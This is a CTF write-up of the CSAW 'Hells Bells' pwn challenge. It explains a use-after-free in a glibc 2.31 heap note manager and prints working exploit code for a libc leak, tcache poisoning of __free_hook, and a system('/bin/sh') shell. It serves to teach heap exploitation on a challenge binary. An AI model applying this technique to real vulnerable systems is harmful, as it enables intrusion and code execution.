---
title: 'Hells Bells — tcache poisoning __free_hook like it''s 2021'
date: 2026-09-15
summary: 'CSAW pwn on glibc 2.31. A create/free/edit/view heap note manager with a use-after-free. Leak libc from the unsorted bin, then poison the tcache freelist to hand out __free_hook as a chunk, write system there, and free("/bin/sh").'
platform: CSAW CTF 2026 Quals
category: pwn
difficulty: medium
tags: [pwn, heap, tcache-poisoning, use-after-free, glibc-231, free-hook]
---

> [!NOTE]
> `thermite-charge` is a note manager — create, free, edit, view, by slot. The binary is PIE and everything looks responsible from the outside. Then you notice `edit` works on freed slots and `glibc 2.31` is printed on the box like a best-before date that's already passed. We are going `tcache poison → __free_hook`, the exploit equivalent of a cover band playing the hits.

## Recon in one breath

Four options, sixteen slots, each slot remembers its size:

```
1) create  2) free  3) edit  4) view
```

`free` doesn't null the slot. `edit` and `view` don't check whether the slot is still alive. That's a use-after-free for both **read** and **write**, which is basically the heap handing you its PIN written on a sticky note.

## Step 1 — libc leak (same unsorted-bin trick, still undefeated)

Allocate something too big for tcache so `free` dumps it in the unsorted bin and glibc backfills its `fd`/`bk` with `main_arena` pointers. Then just *view* the freed slot.

```python
create(0, 0x500, b'A'*8)   # big -> unsorted bin on free
create(1, 0x18,  b'G'*8)   # guard: keep slot0 off the top chunk
free(0)                    # fd now = main_arena+0x60
view(0)                    # UAF read -> libc pointer
leak = u64(io.recv(8))
libc.address = leak - 0x1ecbe0
```

> [!TIP]
> If you're testing locally and not 100% sure of the offset, don't guess — read it. The exploit grabs `libc base` straight out of `/proc/<pid>/maps` and *computes* `UNSORTED_OFF = leak - base`. Offsets are a remote-only tax; locally you have the receipts, so use them. Guessing offsets by vibes is how you spend an hour debugging a working exploit.

## Step 2 — poison the tcache

glibc 2.31 tcache has **no safe-linking** (that landed in 2.32), so a forward pointer in a freed chunk is just a raw address. Freeing two same-size chunks builds a singly linked freelist; `edit` on the most-recently-freed one lets me rewrite its `fd` to *any address I want*. Two allocations later, malloc proudly hands me that address as a "fresh" chunk.

Target: `__free_hook`. If that function pointer is non-NULL, glibc calls it on every `free()` with the freed pointer as the argument. So I point it at `system`, then free a chunk that contains `/bin/sh`.

```python
create(2, 8, b'B'*8)                     # 0x20 chunk
create(3, 8, b'C'*8)                     # 0x20 chunk
free(2)                                  # tcache[0x20] = [2]
free(3)                                  # tcache[0x20] = [3 -> 2]
edit(3, p64(libc.address + FREE_HOOK))   # UAF write: 3.fd = &__free_hook
create(4, 8, b'D'*8)                     # malloc returns chunk 3
create(5, 8, p64(libc.address + SYSTEM)) # malloc returns &__free_hook; write system
```

No mangling, no `heap >> 12` arithmetic, no fighting the allocator. You just write the address you want. 2.31 is so permissive it's almost rude.

## Step 3 — ring the bell

```python
create(6, 8, b'/bin/sh\x00')
free(6)                      # __free_hook fires: system("/bin/sh")
```

`free` sees a hook, calls `system` with the chunk pointer, chunk starts with `/bin/sh`. Shell.

![hells-bells exploit: unsorted-bin leak, tcache poison, and a local shell](./images/hells-bells/hells-bells-shell.png)

Same disclaimer as always: locally I run it under the shipped `ld-2.31.so`/`libc-2.31.so` so the offsets match the real target exactly, pop a shell, and `id` proves the chain. Point it at `remote()` on the box and it's the same five function calls with the actual flag at the end.

> [!NOTE]
> **Why this is nostalgic and not impressive:** modern glibc nuked `__free_hook` and `__malloc_hook` (2.34) and added safe-linking (2.32), so this exact recipe is dead on anything recent — you'd pivot to `_IO_FILE` / `__exit_funcs` / FSOP instead. But when a challenge author ships you a 2.31 libc, they are *inviting* you to the hook party. Rude not to attend.
